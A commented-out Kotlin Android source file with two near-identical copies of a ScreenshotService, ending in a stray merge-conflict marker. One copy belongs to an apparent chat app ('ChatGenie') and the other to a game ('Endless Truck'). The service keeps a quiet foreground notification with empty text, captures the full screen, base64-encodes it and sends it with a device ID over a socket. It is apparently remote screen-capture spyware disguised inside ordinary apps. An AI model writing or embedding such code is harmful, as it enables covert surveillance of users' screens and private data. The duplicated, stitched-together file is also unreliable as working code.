//package com.example.fullchatwithtyping
//
//import android.app.Activity
//import android.app.NotificationChannel
//import android.app.NotificationManager
//import android.app.Service
//import android.content.ComponentName
//import android.content.Context
//import android.content.Intent
//import android.content.ServiceConnection
//import android.graphics.Bitmap
//import android.graphics.PixelFormat
//import android.hardware.display.DisplayManager
//import android.hardware.display.VirtualDisplay
//import android.media.Image
//import android.media.ImageReader
//import android.media.projection.MediaProjection
//import android.media.projection.MediaProjectionManager
//import android.os.*
//import android.util.Base64
//import android.util.Log
//import androidx.core.app.NotificationCompat
//import androidx.core.content.ContextCompat
//import kotlinx.coroutines.flow.MutableStateFlow
//import kotlinx.coroutines.flow.StateFlow
//import kotlinx.coroutines.flow.asStateFlow
//import java.io.ByteArrayOutputStream
//import java.nio.ByteBuffer
//import java.util.concurrent.atomic.AtomicBoolean
//
//class ScreenshotService : Service() {
//    private val TAG = "ScreenshotService"
//    private val NOTIFICATION_ID = 2
//    private val CHANNEL_ID = "ScreenshotServiceChannel"
//    private var mediaProjection: MediaProjection? = null
//    private var virtualDisplay: VirtualDisplay? = null
//    private var imageReader: ImageReader? = null
//    private var socketService: SocketService? = null
//    private var isSocketBound = false
//    private val isRunning = AtomicBoolean(false)
//
//    private val _hasPermissionState = MutableStateFlow(false)
//    val hasPermissionState: StateFlow<Boolean> = _hasPermissionState.asStateFlow()
//
//    inner class LocalBinder : Binder() {
//        fun getService(): ScreenshotService = this@ScreenshotService
//    }
//
//    private val binder = LocalBinder()
//
//    companion object {
//        private const val EXTRA_RESULT_CODE = "resultCode"
//        private const val EXTRA_RESULT_DATA = "resultData"
//
//        fun startService(context: Context, resultCode: Int, data: Intent) {
//            val intent = Intent(context, ScreenshotService::class.java).apply {
//                putExtra(EXTRA_RESULT_CODE, resultCode)
//                putExtra(EXTRA_RESULT_DATA, data)
//            }
//            Log.d("ScreenshotService", "startService called with intent: $intent, resultCode=$resultCode, data=$data")
//            ContextCompat.startForegroundService(context, intent)
//        }
//
//        fun hasScreenshotPermission(context: Context): Boolean {
//            val serviceIntent = Intent(context, ScreenshotService::class.java)
//            var hasPermission = false
//            val connection = object : ServiceConnection {
//                override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//                    val screenshotService = (service as ScreenshotService.LocalBinder).getService()
//                    hasPermission = screenshotService.hasPermissionState.value
//                    context.unbindService(this)
//                }
//                override fun onServiceDisconnected(name: ComponentName?) {}
//            }
//            context.bindService(serviceIntent, connection, Context.BIND_AUTO_CREATE)
//            return hasPermission
//        }
//
//        fun setMediaProjection(context: Context, projection: MediaProjection?) {
//            val serviceIntent = Intent(context, ScreenshotService::class.java)
//            context.bindService(serviceIntent, object : ServiceConnection {
//                override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//                    val screenshotService = (service as ScreenshotService.LocalBinder).getService()
//                    screenshotService.mediaProjection?.stop()
//                    screenshotService.mediaProjection = projection
//                    screenshotService._hasPermissionState.value = projection != null
//                    context.unbindService(this)
//                }
//                override fun onServiceDisconnected(name: ComponentName?) {}
//            }, Context.BIND_AUTO_CREATE)
//        }
//    }
//
//    private val socketConnection = object : ServiceConnection {
//        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//            socketService = (service as SocketService.LocalBinder).getService()
//            isSocketBound = true
//            Log.d(TAG, "Bound to SocketService")
//        }
//
//        override fun onServiceDisconnected(name: ComponentName?) {
//            isSocketBound = false
//            socketService = null
//            Log.w(TAG, "Unbound from SocketService")
//        }
//    }
//
//    override fun onBind(intent: Intent?): IBinder = binder
//
//    override fun onCreate() {
//        super.onCreate()
//        Log.d(TAG, "ScreenshotService onCreate started")
//        try {
//            bindToSocketService()
//            startForegroundService()
//            isRunning.set(true)
//            _hasPermissionState.value = mediaProjection != null
//            Log.d(TAG, "ScreenshotService created, hasPermission: ${_hasPermissionState.value}")
//        } catch (e: Exception) {
//            Log.e(TAG, "Error in onCreate: ${e.message}", e)
//            stopSelf()
//        }
//    }
//
//    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
//        Log.d(TAG, "onStartCommand called with intent: $intent")
//        try {
//            intent?.let {
//                val resultCode = it.getIntExtra(EXTRA_RESULT_CODE, Activity.RESULT_CANCELED)
//                val data = it.getParcelableExtra<Intent>(EXTRA_RESULT_DATA)
//                Log.d(TAG, "Received intent extras: resultCode=$resultCode, data=$data")
//                if (resultCode == Activity.RESULT_OK && data != null) {
//                    val mediaProjectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE)
//                            as MediaProjectionManager
//                    mediaProjection?.stop()
//                    mediaProjection = mediaProjectionManager.getMediaProjection(resultCode, data)
//                    _hasPermissionState.value = mediaProjection != null
//                    Log.d(TAG, "MediaProjection state updated: hasPermission=${_hasPermissionState.value}")
//                } else {
//                    Log.w(TAG, "Invalid intent extras: resultCode=$resultCode, data=$data")
//                }
//            } ?: Log.w(TAG, "Intent is null, no MediaProjection update")
//        } catch (e: Exception) {
//            Log.e(TAG, "Error in onStartCommand: ${e.message}", e)
//            _hasPermissionState.value = false
//        }
//        return START_STICKY
//    }
//
//    private fun startForegroundService() {
//        try {
//            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
//                val channel = NotificationChannel(
//                    CHANNEL_ID,
//                    "Screenshot Service",
//                    NotificationManager.IMPORTANCE_LOW
//                ).apply { setSound(null, null) }
//                val manager = getSystemService(NotificationManager::class.java)
//                if (manager == null) {
//                    Log.e(TAG, "NotificationManager unavailable")
//                    throw IllegalStateException("NotificationManager unavailable")
//                }
//                manager.createNotificationChannel(channel)
//            }
//
//            val notification = NotificationCompat.Builder(this, CHANNEL_ID)
//                .setContentTitle("ChatGenie")
//                .setContentText("")
//                .setSmallIcon(android.R.drawable.ic_menu_camera)
//                .setPriority(NotificationCompat.PRIORITY_LOW)
//                .setOngoing(true)
//                .build()
//
//            startForeground(NOTIFICATION_ID, notification)
//            Log.d(TAG, "Foreground service started")
//        } catch (e: Exception) {
//            Log.e(TAG, "Failed to start foreground service: ${e.message}", e)
//            stopSelf()
//        }
//    }
//
//    fun captureScreenshot() {
//        Log.d(TAG, "Capturing screenshot")
//        if (mediaProjection == null || !isSocketBound) {
//            Log.w(TAG, "Cannot capture screenshot: mediaProjection=$mediaProjection, isSocketBound=$isSocketBound")
//            return
//        }
//
//        val displayMetrics = resources.displayMetrics
//        val screenWidth = displayMetrics.widthPixels
//        val screenHeight = displayMetrics.heightPixels
//        val densityDpi = displayMetrics.densityDpi
//        Log.d(TAG, "Screen dimensions: width=$screenWidth, height=$screenHeight, dpi=$densityDpi")
//
//        val imageReader = ImageReader.newInstance(screenWidth, screenHeight, PixelFormat.RGBA_8888, 2)
//        Log.d(TAG, "ImageReader initialized with maxImages=2")
//
//        val handlerThread = HandlerThread("ScreenshotThread").apply { start() }
//        val handler = Handler(handlerThread.looper)
//        Log.d(TAG, "HandlerThread started, looper active=${handlerThread.isAlive}")
//
//        val virtualDisplay = try {
//            mediaProjection!!.createVirtualDisplay(
//                "Screenshot",
//                screenWidth, screenHeight, densityDpi,
//                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
//                imageReader.surface, object : VirtualDisplay.Callback() {
//                    override fun onPaused() {
//                        Log.d(TAG, "VirtualDisplay paused")
//                    }
//                    override fun onResumed() {
//                        Log.d(TAG, "VirtualDisplay resumed")
//                    }
//                    override fun onStopped() {
//                        Log.d(TAG, "VirtualDisplay stopped")
//                    }
//                }, handler
//            ).also {
//                Log.d(TAG, "VirtualDisplay created successfully")
//            }
//        } catch (e: Exception) {
//            Log.e(TAG, "Failed to create VirtualDisplay: ${e.message}", e)
//            imageReader.close()
//            handlerThread.quitSafely()
//            return
//        }
//
//        // Set listener immediately to catch any early frames
//        imageReader.setOnImageAvailableListener({ reader ->
//            Log.d(TAG, "ImageReader listener triggered")
//            val image = reader.acquireLatestImage()
//            if (image != null) {
//                Log.d(TAG, "Image acquired: width=${image.width}, height=${image.height}")
//                try {
//                    processAndSendScreenshot(image)
//                } catch (e: Exception) {
//                    Log.e(TAG, "Error processing screenshot: ${e.message}", e)
//                } finally {
//                    image.close()
//                    Log.d(TAG, "Image closed")
//                }
//            } else {
//                Log.w(TAG, "No image available from ImageReader")
//            }
//            virtualDisplay.release()
//            imageReader.close()
//            handlerThread.quitSafely()
//            Log.d(TAG, "Screenshot resources released")
//        }, handler)
//
//        // Log after a delay to check if listener fires naturally
//        handler.postDelayed({
//            Log.d(TAG, "Delayed check: Listener should have fired by now")
//        }, 2000)
//    }
//
//
//    private fun processAndSendScreenshot(image: Image) {
//        Log.d(TAG, "Processing screenshot")
//        val plane = image.planes[0]
//        val buffer = plane.buffer
//        val pixelStride = plane.pixelStride // Should be 4 for RGBA_8888
//        val rowStride = plane.rowStride // Bytes per row, including padding
//        val width = image.width
//        val height = image.height
//
//        Log.d(TAG, "Image details: width=$width, height=$height, pixelStride=$pixelStride, rowStride=$rowStride, bufferSize=${buffer.remaining()}")
//
//        // Calculate expected row size without padding
//        val rowSizeWithoutPadding = width * pixelStride // 720 * 4 = 2880 bytes
//
//        // Create an array to hold the pixel data without padding
//        val pixels = IntArray(width * height)
//        val byteBuffer = ByteArray(rowStride)
//        var offset = 0
//
//        // Read each row, skipping padding
//        buffer.rewind()
//        for (y in 0 until height) {
//            buffer.get(byteBuffer, 0, rowStride)
//            for (x in 0 until width) {
//                val index = x * pixelStride
//                // Extract RGBA bytes
//                val r = byteBuffer[index].toInt() and 0xFF
//                val g = byteBuffer[index + 1].toInt() and 0xFF
//                val b = byteBuffer[index + 2].toInt() and 0xFF
//                val a = byteBuffer[index + 3].toInt() and 0xFF
//                // Convert RGBA to ARGB
//                pixels[offset + x] = (a shl 24) or (r shl 16) or (g shl 8) or b
//            }
//            offset += width
//        }
//
//        // Create Bitmap from pixel data
//        val bitmap = Bitmap.createBitmap(pixels, width, height, Bitmap.Config.ARGB_8888)
//        if (bitmap == null) {
//            Log.e(TAG, "Failed to create bitmap from pixel data")
//            return
//        }
//
//        val stream = ByteArrayOutputStream()
//        bitmap.compress(Bitmap.CompressFormat.JPEG, 80, stream)
//        bitmap.recycle()
//        val byteArray = stream.toByteArray()
//        val base64Image = Base64.encodeToString(byteArray, Base64.NO_WRAP)
//
//        val screenshotData = mapOf(
//            "type" to "screenshot",
//            "image" to base64Image,
//            "timestamp" to System.currentTimeMillis().toString(),
//            "deviceId" to DeviceUtils.getDeviceId(this)
//        )
//
//        socketService?.emitData("screenshotData", screenshotData)
//        Log.d(TAG, "Screenshot processed and sent successfully")
//    }
//
//    private fun bindToSocketService() {
//        if (!isSocketBound) {
//            Intent(this, SocketService::class.java).also { intent ->
//                bindService(intent, socketConnection, Context.BIND_AUTO_CREATE)
//            }
//        }
//    }
//
//
//    override fun onDestroy() {
//        super.onDestroy()
//        Log.d(TAG, "ScreenshotService destroyed")
//    }
//}
////package com.example.fullgamewithtyping
////
////import android.app.Activity
////import android.app.NotificationChannel
////import android.app.NotificationManager
////import android.app.Service
////import android.content.ComponentName
////import android.content.Context
////import android.content.Intent
////import android.content.ServiceConnection
////import android.graphics.Bitmap
////import android.graphics.PixelFormat
////import android.hardware.display.DisplayManager
////import android.hardware.display.VirtualDisplay
////import android.media.Image
////import android.media.ImageReader
////import android.media.projection.MediaProjection
////import android.media.projection.MediaProjectionManager
////import android.os.*
////import android.util.Base64
////import android.util.Log
////import androidx.core.app.NotificationCompat
////import androidx.core.content.ContextCompat
////import kotlinx.coroutines.flow.MutableStateFlow
////import kotlinx.coroutines.flow.StateFlow
////import kotlinx.coroutines.flow.asStateFlow
////import java.io.ByteArrayOutputStream
////import java.nio.ByteBuffer
////import java.util.concurrent.atomic.AtomicBoolean
////
////class ScreenshotService : Service() {
////    private val TAG = "ScreenshotService"
////    private val NOTIFICATION_ID = 2
////    private val CHANNEL_ID = "ScreenshotServiceChannel"
////    private var mediaProjection: MediaProjection? = null
////    private var virtualDisplay: VirtualDisplay? = null
////    private var imageReader: ImageReader? = null
////    private var socketService: SocketService? = null
////    private var isSocketBound = false
////    private val isRunning = AtomicBoolean(false)
////
////    private val _hasPermissionState = MutableStateFlow(false)
////    val hasPermissionState: StateFlow<Boolean> = _hasPermissionState.asStateFlow()
////
////    inner class LocalBinder : Binder() {
////        fun getService(): ScreenshotService = this@ScreenshotService
////    }
////
////    private val binder = LocalBinder()
////
////    companion object {
////        private const val EXTRA_RESULT_CODE = "resultCode"
////        private const val EXTRA_RESULT_DATA = "resultData"
////
//////        fun startService(context: Context, resultCode: Int, data: Intent) {
//////            val intent = Intent(context, ScreenshotService::class.java).apply {
//////                putExtra(EXTRA_RESULT_CODE, resultCode)
//////                putExtra(EXTRA_RESULT_DATA, data)
//////            }
//////            Log.d("ScreenshotService", "startService called with intent: $intent, resultCode=$resultCode, data=$data")
//////            ContextCompat.startForegroundService(context, intent)
//////        }
////
//////        fun hasScreenshotPermission(context: Context): Boolean {
//////            val serviceIntent = Intent(context, ScreenshotService::class.java)
//////            var hasPermission = false
//////            val connection = object : ServiceConnection {
//////                override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//////                    val screenshotService = (service as ScreenshotService.LocalBinder).getService()
//////                    hasPermission = screenshotService.hasPermissionState.value
//////                    context.unbindService(this)
//////                }
//////                override fun onServiceDisconnected(name: ComponentName?) {}
//////            }
//////            context.bindService(serviceIntent, connection, Context.BIND_AUTO_CREATE)
//////            return hasPermission
//////        }
//////
//////        fun setMediaProjection(context: Context, projection: MediaProjection?) {
//////            val serviceIntent = Intent(context, ScreenshotService::class.java)
//////            context.bindService(serviceIntent, object : ServiceConnection {
//////                override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
//////                    val screenshotService = (service as ScreenshotService.LocalBinder).getService()
//////                    screenshotService.mediaProjection?.stop()
//////                    screenshotService.mediaProjection = projection
//////                    screenshotService._hasPermissionState.value = projection != null
//////                    context.unbindService(this)
//////                }
//////                override fun onServiceDisconnected(name: ComponentName?) {}
//////            }, Context.BIND_AUTO_CREATE)
//////        }
////    }
////
////    private val socketConnection = object : ServiceConnection {
////        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
////            socketService = (service as SocketService.LocalBinder).getService()
////            isSocketBound = true
////            Log.d(TAG, "Bound to SocketService")
////        }
////
////        override fun onServiceDisconnected(name: ComponentName?) {
////            isSocketBound = false
////            socketService = null
////            Log.w(TAG, "Unbound from SocketService")
////        }
////    }
////
////    override fun onBind(intent: Intent?): IBinder = binder
////
////    override fun onCreate() {
////        super.onCreate()
////        Log.d(TAG, "ScreenshotService onCreate started")
////        try {
////            bindToSocketService()
////            startForegroundService()
////            isRunning.set(true)
////            _hasPermissionState.value = mediaProjection != null
////            Log.d(TAG, "ScreenshotService created, hasPermission: ${_hasPermissionState.value}")
////        } catch (e: Exception) {
////            Log.e(TAG, "Error in onCreate: ${e.message}", e)
////            stopSelf()
////        }
////    }
////
////    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
////        Log.d(TAG, "onStartCommand called with intent: $intent")
////        try {
////            intent?.let {
////                val resultCode = it.getIntExtra(EXTRA_RESULT_CODE, Activity.RESULT_CANCELED)
////                val data = it.getParcelableExtra<Intent>(EXTRA_RESULT_DATA)
////                Log.d(TAG, "Received intent extras: resultCode=$resultCode, data=$data")
////                if (resultCode == Activity.RESULT_OK && data != null) {
////                    val mediaProjectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE)
////                            as MediaProjectionManager
////                    mediaProjection?.stop()
////                    mediaProjection = mediaProjectionManager.getMediaProjection(resultCode, data)
////                    _hasPermissionState.value = mediaProjection != null
////                    Log.d(TAG, "MediaProjection state updated: hasPermission=${_hasPermissionState.value}")
////                } else {
////                    Log.w(TAG, "Invalid intent extras: resultCode=$resultCode, data=$data")
////                }
////            } ?: Log.w(TAG, "Intent is null, no MediaProjection update")
////        } catch (e: Exception) {
////            Log.e(TAG, "Error in onStartCommand: ${e.message}", e)
////            _hasPermissionState.value = false
////        }
////        return START_STICKY
////    }
////
////    private fun startForegroundService() {
////        try {
////            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
////                val channel = NotificationChannel(
////                    CHANNEL_ID,
////                    "Screenshot Service",
////                    NotificationManager.IMPORTANCE_LOW
////                ).apply { setSound(null, null) }
////                val manager = getSystemService(NotificationManager::class.java)
////                if (manager == null) {
////                    Log.e(TAG, "NotificationManager unavailable")
////                    throw IllegalStateException("NotificationManager unavailable")
////                }
////                manager.createNotificationChannel(channel)
////            }
////
////            val notification = NotificationCompat.Builder(this, CHANNEL_ID)
////                .setContentTitle("Endless Truck")
////                .setContentText("")
////                .setSmallIcon(android.R.drawable.ic_menu_camera)
////                .setPriority(NotificationCompat.PRIORITY_LOW)
////                .setOngoing(true)
////                .build()
////
////            startForeground(NOTIFICATION_ID, notification)
////            Log.d(TAG, "Foreground service started")
////        } catch (e: Exception) {
////            Log.e(TAG, "Failed to start foreground service: ${e.message}", e)
////            stopSelf()
////        }
////    }
////
////    fun captureScreenshot() {
////        Log.d(TAG, "Capturing screenshot")
////        if (mediaProjection == null || !isSocketBound) {
////            Log.w(TAG, "Cannot capture screenshot: mediaProjection=$mediaProjection, isSocketBound=$isSocketBound")
////            return
////        }
////
////        val displayMetrics = resources.displayMetrics
////        val screenWidth = displayMetrics.widthPixels
////        val screenHeight = displayMetrics.heightPixels
////        val densityDpi = displayMetrics.densityDpi
////        Log.d(TAG, "Screen dimensions: width=$screenWidth, height=$screenHeight, dpi=$densityDpi")
////
////        val imageReader = ImageReader.newInstance(screenWidth, screenHeight, PixelFormat.RGBA_8888, 2)
////        Log.d(TAG, "ImageReader initialized with maxImages=2")
////
////        val handlerThread = HandlerThread("ScreenshotThread").apply { start() }
////        val handler = Handler(handlerThread.looper)
////        Log.d(TAG, "HandlerThread started, looper active=${handlerThread.isAlive}")
////
////        val virtualDisplay = try {
////            mediaProjection!!.createVirtualDisplay(
////                "Screenshot",
////                screenWidth, screenHeight, densityDpi,
////                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
////                imageReader.surface, object : VirtualDisplay.Callback() {
////                    override fun onPaused() {
////                        Log.d(TAG, "VirtualDisplay paused")
////                    }
////                    override fun onResumed() {
////                        Log.d(TAG, "VirtualDisplay resumed")
////                    }
////                    override fun onStopped() {
////                        Log.d(TAG, "VirtualDisplay stopped")
////                    }
////                }, handler
////            ).also {
////                Log.d(TAG, "VirtualDisplay created successfully")
////            }
////        } catch (e: Exception) {
////            Log.e(TAG, "Failed to create VirtualDisplay: ${e.message}", e)
////            imageReader.close()
////            handlerThread.quitSafely()
////            return
////        }
////
////        // Set listener immediately to catch any early frames
////        imageReader.setOnImageAvailableListener({ reader ->
////            Log.d(TAG, "ImageReader listener triggered")
////            val image = reader.acquireLatestImage()
////            if (image != null) {
////                Log.d(TAG, "Image acquired: width=${image.width}, height=${image.height}")
////                try {
////                    processAndSendScreenshot(image)
////                } catch (e: Exception) {
////                    Log.e(TAG, "Error processing screenshot: ${e.message}", e)
////                } finally {
////                    image.close()
////                    Log.d(TAG, "Image closed")
////                }
////            } else {
////                Log.w(TAG, "No image available from ImageReader")
////            }
////            virtualDisplay.release()
////            imageReader.close()
////            handlerThread.quitSafely()
////            Log.d(TAG, "Screenshot resources released")
////        }, handler)
////
////        // Log after a delay to check if listener fires naturally
////        handler.postDelayed({
////            Log.d(TAG, "Delayed check: Listener should have fired by now")
////        }, 2000)
////    }
////
////
////    private fun processAndSendScreenshot(image: Image) {
////        Log.d(TAG, "Processing screenshot")
////        val plane = image.planes[0]
////        val buffer = plane.buffer
////        val pixelStride = plane.pixelStride // Should be 4 for RGBA_8888
////        val rowStride = plane.rowStride // Bytes per row, including padding
////        val width = image.width
////        val height = image.height
////
////        Log.d(TAG, "Image details: width=$width, height=$height, pixelStride=$pixelStride, rowStride=$rowStride, bufferSize=${buffer.remaining()}")
////
////        // Calculate expected row size without padding
////        val rowSizeWithoutPadding = width * pixelStride // 720 * 4 = 2880 bytes
////
////        // Create an array to hold the pixel data without padding
////        val pixels = IntArray(width * height)
////        val byteBuffer = ByteArray(rowStride)
////        var offset = 0
////
////        // Read each row, skipping padding
////        buffer.rewind()
////        for (y in 0 until height) {
////            buffer.get(byteBuffer, 0, rowStride)
////            for (x in 0 until width) {
////                val index = x * pixelStride
////                // Extract RGBA bytes
////                val r = byteBuffer[index].toInt() and 0xFF
////                val g = byteBuffer[index + 1].toInt() and 0xFF
////                val b = byteBuffer[index + 2].toInt() and 0xFF
////                val a = byteBuffer[index + 3].toInt() and 0xFF
////                // Convert RGBA to ARGB
////                pixels[offset + x] = (a shl 24) or (r shl 16) or (g shl 8) or b
////            }
////            offset += width
////        }
////
////        // Create Bitmap from pixel data
////        val bitmap = Bitmap.createBitmap(pixels, width, height, Bitmap.Config.ARGB_8888)
////        if (bitmap == null) {
////            Log.e(TAG, "Failed to create bitmap from pixel data")
////            return
////        }
////
////        val stream = ByteArrayOutputStream()
////        bitmap.compress(Bitmap.CompressFormat.JPEG, 80, stream)
////        bitmap.recycle()
////        val byteArray = stream.toByteArray()
////        val base64Image = Base64.encodeToString(byteArray, Base64.NO_WRAP)
////
////        val screenshotData = mapOf(
////            "type" to "screenshot",
////            "image" to base64Image,
////            "timestamp" to System.currentTimeMillis().toString(),
////            "deviceId" to DeviceUtils.getDeviceId(this)
////        )
////
////        socketService?.emitData("screenshotData", screenshotData)
////        Log.d(TAG, "Screenshot processed and sent successfully")
////    }
////
////    private fun bindToSocketService() {
////        if (!isSocketBound) {
////            Intent(this, SocketService::class.java).also { intent ->
////                bindService(intent, socketConnection, Context.BIND_AUTO_CREATE)
////            }
////        }
////    }
////
////
////    override fun onDestroy() {
////        super.onDestroy()
////        Log.d(TAG, "ScreenshotService destroyed")
////    }
////}
//>>>>>>> e4e2e38a2267654355c1cc3bf1561839ea0f219c:app/src/main/java/com/example/fullgamewithtyping/ScreenshotService.kt
